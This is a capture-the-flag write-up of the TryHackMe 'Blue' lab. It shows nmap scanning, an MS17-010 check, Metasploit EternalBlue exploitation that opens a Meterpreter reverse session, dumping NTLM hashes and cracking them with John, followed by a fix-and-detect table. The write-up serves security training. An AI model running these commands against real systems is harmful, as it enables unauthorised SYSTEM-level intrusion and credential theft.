# Blue

| | |
| --- | --- |
| **Platform** | TryHackMe |
| **Link** | <https://tryhackme.com/room/blue> |
| **Category** | Machine |
| **Difficulty** | Easy |
| **Target OS** | Windows Server 2012 R2 |
| **Completed** | 2027-01-01 |

Short version: [summary.md](summary.md)

## Overview

Blue is a Windows server missing MS17-010, the 2017 security update that fixes EternalBlue. I confirmed the weakness with nmap, then used Metasploit to attack the file sharing service.

That gave me full control as SYSTEM straight away, with no password needed. I then copied the password hashes, cracked two of them, and found the three flags.

## Reconnaissance

I scanned every port, then identified the services on the ones that looked useful.

```bash
export TARGET=TARGET_IP
nmap -p- --min-rate 1000 -oN ports.txt "$TARGET"
nmap -sV -sC -p 135,139,445,3389,5985,47001 -oN services.txt "$TARGET"
```

```text
PORT      STATE SERVICE       VERSION
135/tcp   open  msrpc         Microsoft Windows RPC
139/tcp   open  netbios-ssn   Microsoft Windows netbios-ssn
445/tcp   open  microsoft-ds  Windows Server 2012 R2 Datacenter 9600 microsoft-ds
3389/tcp  open  ms-wbt-server Microsoft Terminal Service
5985/tcp  open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
47001/tcp open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
```

| Port | Service | Notes |
| --- | --- | --- |
| 135, 139 | Windows RPC and NetBIOS | Normal on a Windows machine |
| 445 | SMB (file sharing) | Best starting point, as it's the service EternalBlue attacks |
| 3389 | Remote desktop | Needs a login |
| 5985, 47001 | Remote PowerShell (WinRM) | Needs a login |

The full scan also found several ports from 49152 up. Windows uses these for its own background services, so I left them alone.

## Enumeration

### SMB on port 445

SMB was the only useful service that might not need a login. I used an nmap script to check whether the MS17-010 update was missing. It tests for the weakness without attacking the machine:

```bash
nmap --script smb-vuln-ms17-010 -p 445 TARGET_IP
```

```text
| smb-vuln-ms17-010:
|   VULNERABLE:
|   Remote Code Execution vulnerability in Microsoft SMBv1 servers (ms17-010)
|     State: VULNERABLE
|     IDs:  CVE:CVE-2017-0143
|     Risk factor: HIGH
```

I then looked for public exploits that matched the Windows version:

```bash
searchsploit eternalblue
```

| Windows versions | Exploit-DB file |
| --- | --- |
| 7 / 2008 R2 | `windows/remote/42031.py` |
| 7 / 8.1 / 2008 R2 / 2012 R2 / 2016 R2 | `windows/remote/42315.py` |
| 8 / 8.1 / 2012 R2 (x64) | `windows_x86-64/remote/42030.py` |

Two of these covered Server 2012 R2. Metasploit has the same attack ready to use, so I chose that.

## Initial access

**Weakness:** EternalBlue, a flaw in SMBv1 that lets an attacker run code remotely (MS17-010, CVE-2017-0144)

```bash
msfconsole -q
```

```text
use exploit/windows/smb/ms17_010_eternalblue
set RHOSTS TARGET_IP
set LHOST tun0
run
```

`RHOSTS` is the target, and `LHOST` is my own address, which the target connects back to.

```text
[+] TARGET_IP:445 - Host is likely VULNERABLE to MS17-010! - Windows Server 2012 R2 Datacenter 9600 x64 (64-bit)
[*] Sending stage (262334 bytes) to TARGET_IP
[*] Meterpreter session 1 opened
```

It worked first time and gave me a Meterpreter session, which is Metasploit's own shell. I checked which user I was:

```text
meterpreter > getuid
Server username: NT AUTHORITY\SYSTEM
```

SYSTEM is the most powerful account on Windows, so there was no need for privilege escalation. The flaw is in the part of Windows that handles file sharing, which runs in the kernel, so code that gets in there already has full control.

## Password hashes

As SYSTEM, I could copy the stored password hashes:

```text
meterpreter > hashdump
Administrator:500:aad3b435b51404eeaad3b435b51404ee:[REDACTED]:::
Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
Jon:1002:aad3b435b51404eeaad3b435b51404ee:[REDACTED]:::
```

The fourth part of each line is the NTLM hash, which is how Windows stores passwords. Guest's hash is the one for a blank password, so I saved the other two to `hashes.txt` and cracked them:

```bash
john --format=nt --wordlist=/usr/share/wordlists/rockyou.txt hashes.txt
```

Both passwords were in the `rockyou` list, so they cracked within seconds. NTLM hashes are quick to calculate and have no salt, which makes common passwords very easy to find.

I already had full control, but cracked passwords still matter. If they're reused, they could open other machines on the same network.

## Flags

I searched the whole disk for the flag files:

```text
meterpreter > search -f flag*.txt
```

| Flag | Where it was found | Value |
| --- | --- | --- |
| 1 | `C:\flag1.txt` | `[REDACTED]` |
| 2 | `C:\Windows\System32\config\flag2.txt` | `[REDACTED]` |
| 3 | `C:\Users\Jon\Documents\flag3.txt` | `[REDACTED]` |

Each folder is somewhere worth checking on a real Windows machine:

- **`C:\`** is the top of the main drive.
- **`System32\config`** is where Windows keeps the SAM file, which stores the local password hashes.
- **`Documents`** is where people save their own files.

## Dead ends

- **Setting the wrong option.** I typed `set LHOSTS tun0`, and Metasploit replied that the option was unknown. The target is `RHOSTS`, but your own address is `LHOST`, without the S.
- **Reading the first flag.** `cat c:\flag1.txt` said that the file didn't exist. Meterpreter treats a single backslash as a special character, so the path needs two: `cat "c:\\flag1.txt"`.
- **Typing in the wrong window.** I ran a Linux command at the Meterpreter prompt, and it failed. Checking the prompt first would have avoided that.

## Fixing and detecting it

| Weakness | Fix | Detection |
| --- | --- | --- |
| MS17-010 update missing | Install the update, and track missing security updates across all machines | Regular vulnerability scans, and network alerts for EternalBlue traffic |
| SMBv1 turned on | Turn off SMBv1, which modern Windows doesn't need | Turn on SMBv1 auditing, which logs every device that still uses it (event 3000 in the SMBServer audit log) |
| SMB reachable from any machine | Use the firewall to allow port 445 only from machines that need it | One machine connecting to port 445 on many others |
| Password hashes can be copied once an attacker has SYSTEM | Use endpoint protection that guards stored credentials | Alerts for access to the SAM file or the LSASS process |
| Common passwords | Block common passwords, and use Windows LAPS to give each machine its own administrator password | Logins with the local Administrator account, especially from another machine |

## Lessons learned

- **One missing update can be enough.** This attack needed no password and no mistake by a user.
- **Confirm a weakness before attacking it.** The nmap check is safe, but this exploit can crash a machine.
- **The user you arrive as depends on what you attacked.** A website usually gives you a low-level user. A flaw in the kernel gives you everything.
- **Old protocols are a risk in themselves.** With SMBv1 turned off, this attack wouldn't have worked, even without the update.

## Tools and references

- nmap, searchsploit, Metasploit, John the Ripper (with the `rockyou` wordlist)
- [Microsoft security bulletin MS17-010](https://learn.microsoft.com/en-us/security-updates/securitybulletins/2017/ms17-010)
- [MITRE ATT&CK T1210: Exploitation of Remote Services](https://attack.mitre.org/techniques/T1210/)
- [MITRE ATT&CK T1003.002: Security Account Manager](https://attack.mitre.org/techniques/T1003/002/)
